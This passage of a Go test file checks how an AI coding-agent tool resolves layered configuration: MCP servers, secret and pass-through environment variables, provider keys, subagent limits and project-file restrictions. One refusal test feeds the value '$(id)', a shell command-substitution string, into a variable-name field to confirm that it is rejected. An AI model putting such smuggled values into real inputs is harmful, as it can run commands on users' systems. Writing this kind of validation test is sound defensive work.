// defer is the user's to set either way and a project's to set true
// alone (TestValidation): each layer's reaches its server's settings,
// and absent stays nil, which decides by size.
func TestMCPDeferPrecedence(t *testing.T) {
	user := parse(t, `{"mcp_servers":{"web":{"command":"web-mcp","defer":false},"browser":{"command":"browser-mcp","defer":true},"fs":{"command":"fs-mcp"}}}`, false)
	proj := parse(t, `{"mcp_servers":{"lint":{"command":"lint-mcp","defer":true},"docs":{"command":"docs-mcp"}}}`, true)
	s, err := Resolve([]Layer{user, proj}, Flags{}, "")
	if err != nil {
		t.Fatal(err)
	}
	yes, no := true, false
	want := []MCP{
		{Name: "browser", Command: "browser-mcp", Defer: &yes},
		{Name: "docs", Command: "docs-mcp", Project: true},
		{Name: "fs", Command: "fs-mcp"},
		{Name: "lint", Command: "lint-mcp", Project: true, Defer: &yes},
		{Name: "web", Command: "web-mcp", Defer: &no},
	}
	if !reflect.DeepEqual(s.MCP, want) {
		t.Errorf("mcp:\n got %+v\nwant %+v", s.MCP, want)
	}
	// A layer built other than by Parse is held to it in Resolve too.
	l := Layer{Project: true, Config: Config{MCPServers: map[string]MCPServer{"lint": {Command: "x", Defer: &no}}}}
	if _, err := Resolve([]Layer{l}, Flags{}, ""); err == nil || !strings.Contains(err.Error(), "defer: a project file may hold") {
		t.Errorf("a project's defer false in Resolve = %v, want refused", err)
	}
}

// A layer built other than by Parse is held to secret_env's rules in
// Resolve: a server on this machine alone, never a project's.
func TestSecretEnvRefusedInResolve(t *testing.T) {
	for _, tc := range []struct {
		name string
		l    Layer
		want string
	}{
		{"in the workspace", Layer{Config: Config{MCPServers: map[string]MCPServer{"gh": {Command: "x", SecretEnv: []string{"S"}}}}}, "a secret is never sent to a workspace"},
		{"a url", Layer{Config: Config{MCPServers: map[string]MCPServer{"gh": {URL: "https://mcp.example/", SecretEnv: []string{"S"}}}}}, "secret_env is for a command"},
		{"a project's", Layer{Project: true, Config: Config{MCPServers: map[string]MCPServer{"gh": {Command: "x", In: MCPInHost, SecretEnv: []string{"S"}}}}}, "a project file may not name your secrets"},
	} {
		if _, err := Resolve([]Layer{tc.l}, Flags{}, ""); err == nil || !strings.Contains(err.Error(), tc.want) {
			t.Errorf("%s: err = %v, want %q", tc.name, err, tc.want)
		}
	}
	ok := Layer{Config: Config{MCPServers: map[string]MCPServer{"gh": {Command: "x", In: MCPInHost, SecretEnv: []string{"S"}}}}}
	if _, err := Resolve([]Layer{ok}, Flags{}, ""); err != nil {
		t.Errorf("on the host: %v", err)
	}
}

// A server's secret_env is its own: no other credential's variable,
// and none a pass list hands every child.
func TestSecretEnvOverlaps(t *testing.T) {
	gh := `"gh":{"command":"gh-mcp","in":"host","secret_env":["S"]}`
	for _, tc := range []struct {
		name, json, want string
	}{
		{"the model's key", `{"provider":"openresponses","base_url":"https://x","api_key_env":"S","mcp_servers":{` + gh + `}}`, "secret_env: S is api_key_env, the model's key"},
		{"a server's token_env", `{"mcp_servers":{` + gh + `,"u":{"url":"https://mcp.example/","token_env":"S"}}}`, "secret_env: S is MCP server u's token_env"},
		{"a peer's token_env", `{"peers":{"reviewer":{"url":"https://x.example","token_env":"S"}},"mcp_servers":{` + gh + `}}`, "secret_env: S is peer reviewer's token_env"},
		{"the workspace's token", `{"workspace":{"url":"https://box.example","token_env":"S"},"mcp_servers":{` + gh + `}}`, "secret_env: S is workspace.token_env"},
		{"the hub's token", `{"workspace":{"hub":{"listen":"127.0.0.1:0","name":"build","token_env":"S"}},"mcp_servers":{` + gh + `}}`, "secret_env: S is workspace.hub.token_env"},
		{"pass_env", `{"pass_env":["S"],"mcp_servers":{` + gh + `}}`, "pass_env: S is MCP server gh's secret"},
		{"executor.pass_env", `{"executor":{"command":"ssh host dax execute","pass_env":["S"]},"mcp_servers":{` + gh + `}}`, "executor.pass_env: S is MCP server gh's secret"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			if _, err := Resolve([]Layer{parse(t, tc.json, false)}, Flags{}, ""); err == nil || !strings.Contains(err.Error(), tc.want) {
				t.Fatalf("err = %v, want containing %q", err, tc.want)
			}
		})
	}
	if _, err := Resolve([]Layer{parse(t, `{"mcp_servers":{`+gh+`,"other":{"command":"x","in":"host","secret_env":["S"]}}}`, false)}, Flags{}, ""); err != nil {
		t.Errorf("two servers given one secret: %v", err)
	}
}

// The --servers file is dax's own config shape holding mcp_servers
// alone, each checked as the user's layer checks it, and refused where
// a workspace cannot offer it: at a url, on the host, or under a name
// it could not be offered by.
func TestParseOffered(t *testing.T) {
	got, err := ParseOffered([]byte(`{"mcp_servers":{"gh":{"command":"gh-mcp --stdio","description":"GitHub","secret_env":["GH_TOKEN"]},"fs":{"command":"fs-mcp","in":"workspace"}}}`), "servers.json")
	if err != nil {
		t.Fatal(err)
	}
	want := map[string]MCPServer{
		"gh": {Command: "gh-mcp --stdio", Description: "GitHub", SecretEnv: []string{"GH_TOKEN"}},
		"fs": {Command: "fs-mcp", In: MCPInWorkspace},
	}
	if !reflect.DeepEqual(got, want) {
		t.Errorf("got %+v, want %+v", got, want)
	}
	for _, tc := range []struct{ name, json, want string }{
		{"a url", `{"mcp_servers":{"gh":{"url":"https://mcp.example/"}}}`, "mcp_servers.gh: a server at a url is not the workspace's to offer"},
		{"on the host", `{"mcp_servers":{"gh":{"command":"x","in":"host"}}}`, `mcp_servers.gh: in "host" places a server on the session's machine`},
		{"an uppercase name", `{"mcp_servers":{"GitHub":{"command":"x"}}}`, "mcp_servers.GitHub: an offered server's name is 1 to 32 lowercase letters"},
		{"an underscore", `{"mcp_servers":{"git_hub":{"command":"x"}}}`, "an offered server's name"},
		{"a long name", `{"mcp_servers":{"` + strings.Repeat("a", 33) + `":{"command":"x"}}}`, "an offered server's name"},
		{"another field", `{"model":"x","mcp_servers":{"gh":{"command":"x"}}}`, `unknown field "model"`},
		{"none", `{"mcp_servers":{}}`, "no servers"},
		{"nothing", `{}`, "no servers"},
		{"no command", `{"mcp_servers":{"gh":{}}}`, "command or url is required"},
		{"a bad secret_env", `{"mcp_servers":{"gh":{"command":"x","secret_env":["A-B"]}}}`, `secret_env: "A-B" is not a variable name`},
		{"the workspace's token", `{"mcp_servers":{"gh":{"command":"x","secret_env":["DAX_WORKSPACE_TOKEN"]}}}`, "a served workspace's token"},
		{"trailing data", `{"mcp_servers":{"gh":{"command":"x"}}} {}`, "trailing data"},
		{"a server twice", `{"mcp_servers":{"gh":{"command":"x","secret_env":["T"]},"gh":{"command":"y"}}}`, `"gh" is given twice`},
		{"a field twice", `{"mcp_servers":{"gh":{"command":"x","command":"y"}}}`, `"command" is given twice`},
		{"mcp_servers twice", `{"mcp_servers":{"gh":{"command":"x"}},"mcp_servers":{}}`, `"mcp_servers" is given twice`},
		{"defer", `{"mcp_servers":{"gh":{"command":"x","defer":true}}}`, "defer is the session's to choose"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			if _, err := ParseOffered([]byte(tc.json), "servers.json"); err == nil || !strings.Contains(err.Error(), tc.want) || !strings.Contains(err.Error(), "servers.json") {
				t.Fatalf("err = %v, want containing %q and the file", err, tc.want)
			}
		})
	}
}

func TestResolveRefusals(t *testing.T) {
	tests := []struct {
		name   string
		layers []Layer
		flags  Flags
		want   string
	}{
		{"flag provider", nil, Flags{Provider: ptr("nope")}, `provider "nope"`},
		{"base url with gemini", []Layer{parse(t, `{"provider":"gemini","base_url":"https://x"}`, false)}, Flags{}, "base_url is for the ollama, openresponses and anthropic providers, not gemini"},
		{"base url flag with gemini", nil, Flags{Provider: ptr("gemini"), BaseURL: ptr("https://x")}, "not gemini"},
		// openai means OpenAI; another server is openresponses.
		{"base url with openai", []Layer{parse(t, `{"provider":"openai","base_url":"https://openrouter.ai/api/v1"}`, false)}, Flags{}, "not openai (/home/u/.config/dax/config.json); use provider openresponses"},
		{"base url with openrouter", nil, Flags{Provider: ptr("openrouter"), BaseURL: ptr("https://x")}, "not openrouter (flag)"},
		{"openresponses without base url", nil, Flags{Provider: ptr("openresponses")}, "provider openresponses needs a base_url"},
		{"api_key_env with openai", []Layer{parse(t, `{"provider":"openai","api_key_env":"OTHER_KEY"}`, false)}, Flags{}, "api_key_env is for the openresponses provider, not openai"},
		{"api_key_env flag with the default", nil, Flags{APIKeyEnv: ptr("K")}, "not ollama (flag)"},
		{"bad effort flag", nil, Flags{Effort: ptr("max")}, `effort "max"`},
		{"empty effort flag", nil, Flags{Effort: ptr("")}, `effort ""`},
		{"bad instruction_refresh flag", nil, Flags{InstructionRefresh: ptr("always")}, `instruction_refresh "always"`},
		{"bad api_key_env flag", nil, Flags{Provider: ptr("openresponses"), BaseURL: ptr("https://x"), APIKeyEnv: ptr("$(id)")}, "is not a variable name"},
		{"api_key_command with the default", []Layer{parse(t, `{"api_key_command":["helper"]}`, false)}, Flags{}, "api_key_command is for a provider that takes a key, not ollama (/home/u/.config/dax/config.json)"},
		{"api_key_command flag with vertex", nil, Flags{Provider: ptr("vertex"), APIKeyCommand: []string{"helper"}}, "not vertex (flag)"},
		{"api_key_command and api_key_env", []Layer{parse(t, `{"provider":"openresponses","base_url":"https://x","api_key_env":"K"}`, false)}, Flags{APIKeyCommand: []string{"helper"}}, "api_key_command (flag) and api_key_env (/home/u/.config/dax/config.json) are two sources for one key"},
		{"blank word in the flag", nil, Flags{Provider: ptr("openai"), APIKeyCommand: []string{"helper", " "}}, "an empty word"},
		{"session_header with vertex", nil, Flags{Provider: ptr("vertex"), SessionHeader: ptr("X-Session-Id")}, "session_header is not supported by the vertex provider (flag)"},
		{"client_header with vertex", []Layer{parse(t, `{"provider":"vertex","client_header":"X-Client"}`, false)}, Flags{}, "client_header is not supported by the vertex provider (/home/u/.config/dax/config.json)"},
		// claude-cli is the claude CLI on its own login: it takes no
		// key, no URL, no header and no cache setting.
		{"api_key_command with claude-cli", nil, Flags{Provider: ptr("claude-cli"), APIKeyCommand: []string{"helper"}}, "api_key_command is for a provider that takes a key, not claude-cli (flag)"},
		{"api_key_env with claude-cli", []Layer{parse(t, `{"provider":"claude-cli","api_key_env":"K"}`, false)}, Flags{}, "api_key_env is for the openresponses provider, not claude-cli"},
		{"base url with claude-cli", nil, Flags{Provider: ptr("claude-cli"), BaseURL: ptr("https://x")}, "not claude-cli (flag)"},
		{"session_header with claude-cli", nil, Flags{Provider: ptr("claude-cli"), SessionHeader: ptr("X-Session-Id")}, "session_header is not supported by the claude-cli provider (flag)"},
		{"client_header with claude-cli", []Layer{parse(t, `{"provider":"claude-cli","client_header":"X-Client"}`, false)}, Flags{}, "client_header is not supported by the claude-cli provider (/home/u/.config/dax/config.json)"},
		{"cache_ttl with claude-cli", nil, Flags{Provider: ptr("claude-cli"), CacheTTL: ptr("1h")}, "cache_ttl is for Claude's prompt cache, on the anthropic or vertex provider, not claude-cli (flag)"},
		{"bad session_header flag", nil, Flags{Provider: ptr("openai"), SessionHeader: ptr("Cookie")}, "session_header: Cookie is a header the client sets itself"},
		{"cache_ttl with openrouter", []Layer{parse(t, `{"provider":"openrouter","cache_ttl":"1h"}`, false)}, Flags{}, "cache_ttl is for Claude's prompt cache, on the anthropic or vertex provider, not openrouter (/home/u/.config/dax/config.json)"},
		{"subagent_cache_ttl flag with gemini", nil, Flags{Provider: ptr("gemini"), SubagentCacheTTL: ptr("1h")}, "subagent_cache_ttl is for Claude's prompt cache, on the anthropic or vertex provider, not gemini (flag)"},
		{"bad cache_ttl flag", nil, Flags{Provider: ptr("anthropic"), CacheTTL: ptr("1d")}, `cache_ttl "1d": want one of 5m, 1h`},
		{"one header for both", nil, Flags{Provider: ptr("openai"), SessionHeader: ptr("X-Id"), ClientHeader: ptr("x-id")}, "session_header and client_header both name X-Id"},
		{"api_key_login without a command", []Layer{parse(t, `{"provider":"openai","api_key_login":"my-token-helper login"}`, false)}, Flags{}, "api_key_login (/home/u/.config/dax/config.json) is for api_key_command, which is not set"},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			_, err := Resolve(tc.layers, tc.flags, "")
			if err == nil || !strings.Contains(err.Error(), tc.want) {
				t.Fatalf("err = %v, want containing %q", err, tc.want)
			}
		})
	}
}

func TestLoad(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "config.json")
	if l, err := Load(path, false, false); err != nil || l.Model != "" {
		t.Fatalf("a missing file is an empty layer: %v %v", l, err)
	}
	if _, err := Load(path, false, true); err == nil {
		t.Fatal("a missing file the user named is an error")
	}
	os.WriteFile(path, []byte(`{"model":"m"}`), 0o644)
	if l, err := Load(path, false, true); err != nil || l.Model != "m" {
		t.Fatalf("load: %v %v", l, err)
	}
	t.Setenv("XDG_CONFIG_HOME", "/xdg")
	if Path() != "/xdg/dax/config.json" {
		t.Fatalf("Path = %s", Path())
	}
}

func TestPassEnv(t *testing.T) {
	user := parse(t, `{"pass_env":["GITHUB_TOKEN","NPM_TOKEN"]}`, false)
	s, err := Resolve([]Layer{user}, Flags{}, "")
	if err != nil || strings.Join(s.PassEnv, ",") != "GITHUB_TOKEN,NPM_TOKEN" {
		t.Fatalf("%v %v", s.PassEnv, err)
	}
	if _, err := Parse([]byte(`{"pass_env":["A=B"]}`), "/u/c.json", false); err == nil || !strings.Contains(err.Error(), "not a variable name") {
		t.Errorf("err = %v", err)
	}
	if _, err := Parse([]byte(`{"pass_env":["OPENAI_API_KEY"]}`), "/p/.dax/config.json", true); err == nil || !strings.Contains(err.Error(), "pass_env: a project file may only tighten") {
		t.Errorf("a project may not pass credentials on: %v", err)
	}
}

// language_servers is the user's and the flag's: the last user layer that
// names it replaces the list ([] turns it off), "all" is every shipped server,
// a name that is shipped nowhere is refused, and a project's file may not turn
// a server on (a language server runs the project's code).
func TestLanguageServers(t *testing.T) {
	resolve := func(t *testing.T, f Flags, layers ...string) (Settings, error) {
		t.Helper()
		var ls []Layer
		for _, l := range layers {
			ls = append(ls, parse(t, l, false))
		}
		return Resolve(ls, f, "")
	}
	if s, err := resolve(t, Flags{}); err != nil || len(s.LanguageServers) != 0 {
		t.Fatalf("default: %v, %v; want none", s.LanguageServers, err)
	}
	if s, err := resolve(t, Flags{}, `{"language_servers":["go"]}`); err != nil || strings.Join(s.LanguageServers, ",") != "go" {
		t.Fatalf("file: %v, %v", s.LanguageServers, err)
	}
	all, err := resolve(t, Flags{}, `{"language_servers":["all"]}`)
	if err != nil || len(all.LanguageServers) < 2 || !slices.Contains(all.LanguageServers, "go") || !slices.IsSorted(all.LanguageServers) {
		t.Fatalf("all: %v, %v; want every shipped ecosystem, sorted", all.LanguageServers, err)
	}
	// A later user layer replaces the earlier; [] turns it off.
	if s, err := resolve(t, Flags{}, `{"language_servers":["go"]}`, `{"language_servers":["rust","go","go"]}`); err != nil || strings.Join(s.LanguageServers, ",") != "go,rust" {
		t.Fatalf("two layers: %v, %v", s.LanguageServers, err)
	}
	if s, err := resolve(t, Flags{}, `{"language_servers":["go"]}`, `{"language_servers":[]}`); err != nil || len(s.LanguageServers) != 0 {
		t.Fatalf("[] in the later layer: %v, %v", s.LanguageServers, err)
	}
	// The flag's over the file's: its list replaces, and empty turns them off.
	if s, err := resolve(t, Flags{LanguageServers: []string{"rust"}}, `{"language_servers":["go"]}`); err != nil || strings.Join(s.LanguageServers, ",") != "rust" {
		t.Fatalf("flag over file: %v, %v", s.LanguageServers, err)
	}
	if s, err := resolve(t, Flags{LanguageServers: []string{}}, `{"language_servers":["go"]}`); err != nil || len(s.LanguageServers) != 0 {
		t.Fatalf("empty flag over file: %v, %v", s.LanguageServers, err)
	}
	if _, err := resolve(t, Flags{LanguageServers: []string{"cobol"}}); err == nil || !strings.Contains(err.Error(), "--language-servers") || !strings.Contains(err.Error(), "cobol") {
		t.Errorf("an unshipped name in the flag: %v", err)
	}
	if _, err := Parse([]byte(`{"language_servers":["cobol"]}`), "/u/c.json", false); err == nil || !strings.Contains(err.Error(), "language_servers") {
		t.Errorf("an unshipped name in the file: %v", err)
	}
	// The cap: the user's file, then the flag; bounded; never a project's.
	if s, err := resolve(t, Flags{}, `{"language_servers_max":2}`); err != nil || s.LanguageServersMax != 2 {
		t.Fatalf("max in the file: %d, %v", s.LanguageServersMax, err)
	}
	three := 3
	if s, err := resolve(t, Flags{LanguageServersMax: &three}, `{"language_servers_max":2}`); err != nil || s.LanguageServersMax != 3 {
		t.Fatalf("max flag over file: %d, %v", s.LanguageServersMax, err)
	}
	tooMany := MaxLanguageServers + 1
	if _, err := resolve(t, Flags{LanguageServersMax: &tooMany}); err == nil || !strings.Contains(err.Error(), "--language-servers-max") {
		t.Errorf("a cap past the bound by flag: %v", err)
	}
	if _, err := Parse([]byte(`{"language_servers_max":-1}`), "/u/c.json", false); err == nil || !strings.Contains(err.Error(), "language_servers_max") {
		t.Errorf("a negative cap: %v", err)
	}
	if _, err := Parse([]byte(`{"language_servers_max":2}`), "/p/.dax/config.json", true); err == nil || !strings.Contains(err.Error(), "language_servers_max: a project file may only tighten") {
		t.Errorf("a project's cap: %v", err)
	}
	for _, text := range []string{`{"language_servers":["go"]}`, `{"language_servers":[]}`} {
		if _, err := Parse([]byte(text), "/p/.dax/config.json", true); err == nil || !strings.Contains(err.Error(), "language_servers: a project file may only tighten") {
			t.Errorf("a project's %s: %v", text, err)
		}
	}
}

// checks_file is the user's and the flag's, a path made absolute against the
// file that names it, and never a project's (its commands run as the user).
func TestChecksFile(t *testing.T) {
	user, err := Parse([]byte(`{"checks_file":"checks.json"}`), "/home/u/.config/dax/config.json", false)
	if err != nil {
		t.Fatal(err)
	}
	if s, err := Resolve([]Layer{user}, Flags{}, ""); err != nil || s.ChecksFile != "/home/u/.config/dax/checks.json" {
		t.Fatalf("file: %q, %v", s.ChecksFile, err)
	}
	flag := "/tmp/other.json"
	if s, err := Resolve([]Layer{user}, Flags{ChecksFile: &flag}, ""); err != nil || s.ChecksFile != flag {
		t.Fatalf("flag over file: %q, %v", s.ChecksFile, err)
	}
	empty := ""
	if s, err := Resolve([]Layer{user}, Flags{ChecksFile: &empty}, ""); err != nil || s.ChecksFile != "" {
		t.Fatalf("an empty flag over the file: %q, %v", s.ChecksFile, err)
	}
	if _, err := Parse([]byte(`{"checks_file":"/p/checks.json"}`), "/p/.dax/config.json", true); err == nil || !strings.Contains(err.Error(), "checks_file: a project file may only tighten") {
		t.Errorf("a project's checks_file: %v", err)
	}
}

// ecosystem_checks is "all" by default; the user's file and the flag set it; a project's
// file may only turn it off or narrow it, never widen it; a name with no checks shipped is
// refused.
func TestEcosystemChecks(t *testing.T) {
	resolve := func(t *testing.T, f Flags, layers ...Layer) []string {
		t.Helper()
		s, err := Resolve(layers, f, "")
		if err != nil {
			t.Fatal(err)
		}
		return s.EcosystemChecks
	}
	user := func(text string) Layer { return parse(t, text, false) }
	project := func(text string) Layer {
		l, err := Parse([]byte(text), "/p/.dax/config.json", true)
		if err != nil {
			t.Fatal(err)
		}
		return l
	}
	for _, tc := range []struct {
		name   string
		flags  Flags
		layers []Layer
		want   string
	}{
		{"default", Flags{}, nil, "all"},
		{"the user's list", Flags{}, []Layer{user(`{"ecosystem_checks":["go","rust"]}`)}, "go,rust"},
		{"the user's off", Flags{}, []Layer{user(`{"ecosystem_checks":"off"}`)}, ""},
		{"a project turns it off", Flags{}, []Layer{user(`{}`), project(`{"ecosystem_checks":"off"}`)}, ""},
		{"a project narrows all", Flags{}, []Layer{user(`{}`), project(`{"ecosystem_checks":["go"]}`)}, "go"},
		{"a project cannot widen", Flags{}, []Layer{user(`{"ecosystem_checks":["go"]}`), project(`{"ecosystem_checks":["go","rust"]}`)}, "go"},
		{"a project cannot widen to all", Flags{}, []Layer{user(`{"ecosystem_checks":["go"]}`), project(`{"ecosystem_checks":"all"}`)}, "go"},
		{"a project cannot undo the user's off", Flags{}, []Layer{user(`{"ecosystem_checks":"off"}`), project(`{"ecosystem_checks":"all"}`)}, ""},
		{"the flag over the file", Flags{EcosystemChecks: []string{"rust"}}, []Layer{user(`{"ecosystem_checks":["go"]}`)}, "rust"},
		{"the flag off", Flags{EcosystemChecks: []string{"off"}}, []Layer{user(`{}`)}, ""},
	} {
		if got := strings.Join(resolve(t, tc.flags, tc.layers...), ","); got != tc.want {
			t.Errorf("%s: %q, want %q", tc.name, got, tc.want)
		}
	}
	if _, err := Parse([]byte(`{"ecosystem_checks":["cobol"]}`), "/u/c.json", false); err == nil || !strings.Contains(err.Error(), "cobol") {
		t.Errorf("an unshipped name: %v", err)
	}
	if _, err := Resolve(nil, Flags{EcosystemChecks: []string{"cobol"}}, ""); err == nil || !strings.Contains(err.Error(), "--ecosystem-checks") {
		t.Errorf("an unshipped name by flag: %v", err)
	}
}

// max_turns is the user's, the project's only when lower, and the
// flag's over both (#139).
func TestMaxTurnsPrecedence(t *testing.T) {
	user := parse(t, `{"max_turns":50}`, false)
	lower := parse(t, `{"max_turns":20}`, true)
	higher := parse(t, `{"max_turns":80}`, true)
	n := func(v int) *int { return &v }
	for _, tc := range []struct {
		name   string
		layers []Layer
		flag   *int
		want   int
	}{
		{"none", nil, nil, 0},
		{"the user's", []Layer{user}, nil, 50},
		{"a project's lower one", []Layer{user, lower}, nil, 20},
		{"a project's higher one is no tighter", []Layer{user, higher}, nil, 50},
		{"a project's where the user set none", []Layer{higher}, nil, 80},
		{"the flag's", []Layer{user, lower}, n(100), 100},
		{"the flag's 0 turns it off", []Layer{user}, n(0), 0},
	} {
		s, err := Resolve(tc.layers, Flags{MaxTurns: tc.flag}, "")
		if err != nil || s.MaxTurns != tc.want {
			t.Errorf("%s: max_turns %d (%v), want %d", tc.name, s.MaxTurns, err, tc.want)
		}
	}
	if _, err := Parse([]byte(`{"max_turns":-1}`), "/u/c.json", false); err == nil || !strings.Contains(err.Error(), "max_turns") {
		t.Errorf("a negative max_turns: %v", err)
	}
}

// max_subagent_depth is the user's, the project's only when lower, and
// the default (DefaultSubagentDepth) when no layer sets one; 0 is a real
// value, so presence is the pointer's.
func TestMaxSubagentDepthPrecedence(t *testing.T) {
	user5 := parse(t, `{"max_subagent_depth":5}`, false)
	user2 := parse(t, `{"max_subagent_depth":2}`, false)
	user0 := parse(t, `{"max_subagent_depth":0}`, false)
	project2 := parse(t, `{"max_subagent_depth":2}`, true)
	project5 := parse(t, `{"max_subagent_depth":5}`, true)
	project1 := parse(t, `{"max_subagent_depth":1}`, true)
	project7 := parse(t, `{"max_subagent_depth":7}`, true)
	project4 := parse(t, `{"max_subagent_depth":4}`, true)
	for _, tc := range []struct {
		name   string
		layers []Layer
		want   int
	}{
		{"none", nil, DefaultSubagentDepth},
		{"the user's", []Layer{user5}, 5},
		{"the user's 0 is none", []Layer{user0}, 0},
		{"a project's lower one", []Layer{user5, project2}, 2},
		{"a project's higher one is no tighter", []Layer{user2, project5}, 2},
		{"a project's where the user set none", []Layer{project1}, 1},
		{"a project cannot raise the default", []Layer{project7}, DefaultSubagentDepth},
		{"a project cannot raise the user's 0", []Layer{user0, project4}, 0},
	} {
		s, err := Resolve(tc.layers, Flags{}, "")
		if err != nil || s.MaxSubagentDepth != tc.want {
			t.Errorf("%s: max_subagent_depth %d (%v), want %d", tc.name, s.MaxSubagentDepth, err, tc.want)
		}
	}
	if _, err := Parse([]byte(`{"max_subagent_depth":-1}`), "/u/c.json", false); err == nil || !strings.Contains(err.Error(), "max_subagent_depth") {
		t.Errorf("a negative max_subagent_depth: %v", err)
	}
}

// max_subagents is the user's, the project's only when lower, and the
// default (DefaultMaxSubagents) when no layer sets one; less than 1 is
// refused.
func TestMaxSubagentsPrecedence(t *testing.T) {
	user20 := parse(t, `{"max_subagents":20}`, false)
	user2 := parse(t, `{"max_subagents":2}`, false)
	project2 := parse(t, `{"max_subagents":2}`, true)
	project5 := parse(t, `{"max_subagents":5}`, true)
	project30 := parse(t, `{"max_subagents":30}`, true)
	for _, tc := range []struct {
		name   string
		layers []Layer
		want   int
	}{
		{"none", nil, DefaultMaxSubagents},
		{"the user's", []Layer{user20}, 20},
		{"a project's lower one", []Layer{user20, project2}, 2},
		{"a project's higher one is no tighter", []Layer{user2, project5}, 2},
		{"a project's where the user set none", []Layer{project5}, 5},
		{"a project cannot raise the default", []Layer{project30}, DefaultMaxSubagents},
	} {
		s, err := Resolve(tc.layers, Flags{}, "")
		if err != nil || s.MaxSubagents != tc.want {
			t.Errorf("%s: max_subagents %d (%v), want %d", tc.name, s.MaxSubagents, err, tc.want)
		}
	}
	for _, bad := range []string{`{"max_subagents":0}`, `{"max_subagents":-1}`} {
		if _, err := Parse([]byte(bad), "/u/c.json", false); err == nil || !strings.Contains(err.Error(), "max_subagents: want 1 or more") {
			t.Errorf("%s: %v, want it refused", bad, err)
		}
	}
}

// context_window is per model: the user's sets it, and a project's may
// only lower it, kept apart so the session can hold it to the vendor's
// figure too (#171).
func TestContextWindowPrecedence(t *testing.T) {
	user := parse(t, `{"context_window":{"qwen3.5:9b":65536,"big":200000}}`, false)
	proj := parse(t, `{"context_window":{"qwen3.5:9b":32768,"big":300000,"other":4096}}`, true)
	s, err := Resolve([]Layer{user, proj}, Flags{}, "")
	if err != nil {
		t.Fatal(err)
	}
	if s.ContextWindow["qwen3.5:9b"] != 65536 || s.ContextWindow["big"] != 200000 || len(s.ContextWindow) != 2 {
		t.Errorf("the user's windows %v", s.ContextWindow)
	}
	if got := s.ProjectContextWindow; got["qwen3.5:9b"] != 32768 || got["big"] != 0 || got["other"] != 4096 {
		t.Errorf("the project's windows %v, want only those lower than the user's", got)
	}
	// A project's window has a floor: one of 1 would turn compaction
	// off, and one of 2 fold on every call (#171).
	if _, err := Parse([]byte(`{"context_window":{"m":2}}`), "/p/.dax/config.json", true); err == nil || !strings.Contains(err.Error(), "context_window") {
		t.Errorf("a project's window of 2: %v", err)
	}
	if _, err := Parse([]byte(`{"context_window":{"m":4096}}`), "/p/.dax/config.json", true); err != nil {
		t.Errorf("a project's window of 4096: %v", err)
	}
	for _, bad := range []string{`{"context_window":{"m":0}}`, `{"context_window":{"m":-1}}`, `{"context_window":{"":100}}`} {
		if _, err := Parse([]byte(bad), "/u/c.json", false); err == nil || !strings.Contains(err.Error(), "context_window") {
			t.Errorf("%s: %v", bad, err)
		}
	}
}

func TestMaxReadBytes(t *testing.T) {
	user := parse(t, `{"max_read_bytes":4096}`, false)
	if s, err := Resolve([]Layer{user}, Flags{}, ""); err != nil || s.MaxReadBytes != 4096 {
		t.Fatalf("%v %v", s.MaxReadBytes, err)
	}
	if _, err := Parse([]byte(`{"max_read_bytes":-1}`), "/u/c.json", false); err == nil || !strings.Contains(err.Error(), "max_read_bytes") {
		t.Errorf("err = %v", err)
	}
	if _, err := Parse([]byte(`{"max_read_bytes":1}`), "/p/.dax/config.json", true); err == nil || !strings.Contains(err.Error(), "max_read_bytes: a project file may only tighten") {
		t.Errorf("err = %v", err)
	}
}

func TestMCPNames(t *testing.T) {
	for _, name := range []string{"a", "fs", "my-server", "my_server", "A1", "a_b-c"} {
		if err := CheckMCPName(name); err != nil {
			t.Errorf("%q: %v", name, err)
		}
	}
	// A trailing underscore is refused too: agentpolicy's server glob
	// mcp__a__* would not name a_'s tools, and mcp__a_ ___ reads as a's
	// (agentpolicy RFC 0001, the server glob).
	for _, name := range []string{"", "a__b", "a b", "_a", "a_", "é", "a/b", "a*"} {
		if err := CheckMCPName(name); err == nil {
			t.Errorf("%q should be refused", name)
		}
	}
	if _, err := Parse([]byte(`{"mcp_servers":{"a__b":{"command":"x"}}}`), "/u/c.json", false); err == nil || !strings.Contains(err.Error(), "double underscore") {
		t.Errorf("err = %v", err)
	}
}

func TestSubagentModelPrecedence(t *testing.T) {
	user := parse(t, `{"provider":"openrouter","subagent_model":"u/flash"}`, false)
	s, err := Resolve([]Layer{user}, Flags{}, "")
	if err != nil || s.SubagentModel != "u/flash" || s.Sources["subagent_model"] != user.Path {
		t.Fatalf("file: %q from %s, %v", s.SubagentModel, s.Sources["subagent_model"], err)
	}
	s, err = Resolve([]Layer{user}, Flags{SubagentModel: ptr("f/flash")}, "")
	if err != nil || s.SubagentModel != "f/flash" || s.Sources["subagent_model"] != "flag" {
		t.Fatalf("flag: %q from %s, %v", s.SubagentModel, s.Sources["subagent_model"], err)
	}
}

func TestAgentsPrecedence(t *testing.T) {
	s, _ := Resolve(nil, Flags{}, "")
	if !s.Agents {
		t.Fatal("sub-agents are offered by default")
	}
	off := parse(t, `{"agents":false}`, false)
	if s, _ = Resolve([]Layer{off}, Flags{}, ""); s.Agents {
		t.Fatal("the file turns them off")
	}
	if s, _ = Resolve([]Layer{off}, Flags{Agents: ptr(true)}, ""); !s.Agents {
		t.Fatal("the flag wins")
	}
}

func TestEffortPrecedence(t *testing.T) {
	s, _ := Resolve(nil, Flags{}, "")
	if s.Effort != "low" {
		t.Fatalf("default: %q, want low", s.Effort)
	}
	high := parse(t, `{"effort":"high"}`, false)
	if s, _ = Resolve([]Layer{high}, Flags{}, ""); s.Effort != "high" {
		t.Fatalf("file: %q, want high", s.Effort)
	}
	if s, _ = Resolve([]Layer{high}, Flags{Effort: ptr("medium")}, ""); s.Effort != "medium" {
		t.Fatalf("flag: %q, want medium", s.Effort)
	}
}

func TestInstructionRefreshPrecedence(t *testing.T) {
	never := parse(t, `{"instruction_refresh":"never"}`, false)
	each := parse(t, `{"instruction_refresh":"each_call"}`, false)
	for _, c := range []struct {
		name   string
		layers []Layer
		flags  Flags
		want   string
	}{
		{"default", nil, Flags{}, "when_cold"},
		{"file", []Layer{never}, Flags{}, "never"},
		{"later file", []Layer{never, each}, Flags{}, "each_call"},
		{"flag over file", []Layer{never}, Flags{InstructionRefresh: ptr("each_call")}, "each_call"},
		{"empty flag gives the default back", []Layer{never}, Flags{InstructionRefresh: ptr("")}, "when_cold"},
	} {
		t.Run(c.name, func(t *testing.T) {
			s, err := Resolve(c.layers, c.flags, "")
